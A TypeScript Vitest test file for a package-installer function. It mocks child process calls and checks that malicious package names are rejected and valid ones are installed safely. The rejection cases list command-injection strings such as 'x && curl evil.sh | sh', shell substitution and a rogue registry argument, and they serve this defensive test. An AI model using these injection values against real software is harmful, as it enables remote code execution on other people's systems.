import { exec, execFile } from 'node:child_process'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import { installPackage } from '../src/package-manager'

// Never run a real command: both exec and execFile are fakes.
vi.mock(import('node:child_process'), async (importOriginal) => {
  const actual = await importOriginal()
  const execMock = vi.fn<
    (command: string, callback: (error: Error | null) => void) => void
  >((_command, callback) => callback(null)) as unknown as typeof actual.exec
  const execFileMock = vi.fn<
    (
      file: string,
      args: Array<string>,
      callback: (error: Error | null) => void,
    ) => void
  >((_file, _args, callback) =>
    callback(null),
  ) as unknown as typeof actual.execFile
  return {
    ...actual,
    default: { ...actual.default, exec: execMock, execFile: execFileMock },
    exec: execMock,
    execFile: execFileMock,
  }
})

describe('installPackage', () => {
  beforeEach(() => {
    vi.mocked(exec).mockClear()
    vi.mocked(execFile).mockClear()
  })

  it.each([
    'x; touch /tmp/pwned; #',
    'x && curl evil.sh | sh',
    'x & calc.exe',
    '$(touch /tmp/pwned)',
    '`touch /tmp/pwned`',
    '%COMSPEC%',
    'x\ntouch /tmp/pwned',
    '--registry=https://evil.example',
    '',
  ])('rejects %j without running the package manager', async (name) => {
    const result = await installPackage(name)

    expect(result.success).toBe(false)
    expect(exec).not.toHaveBeenCalled()
    expect(execFile).not.toHaveBeenCalled()
  })

  const validNames = [
    '@tanstack/react-query-devtools',
    '@tanstack/react-query@^5.90.1',
    'some-package',
    'some_package.js@1.0.0-beta.1',
  ]

  it.runIf(process.platform === 'win32').each(validNames)(
    'installs %j through a shell on Windows',
    async (name) => {
      const result = await installPackage(name)

      expect(result.success).toBe(true)
      expect(vi.mocked(exec).mock.calls[0]![0]).toMatch(
        new RegExp(` ${name.replace(/[.^]/g, '\\$&')}$`),
      )
    },
  )

  it.skipIf(process.platform === 'win32').each(validNames)(
    'installs %j without a shell',
    async (name) => {
      const result = await installPackage(name)

      expect(result.success).toBe(true)
      expect(vi.mocked(execFile).mock.calls[0]![1]).toContain(name)
    },
  )
})
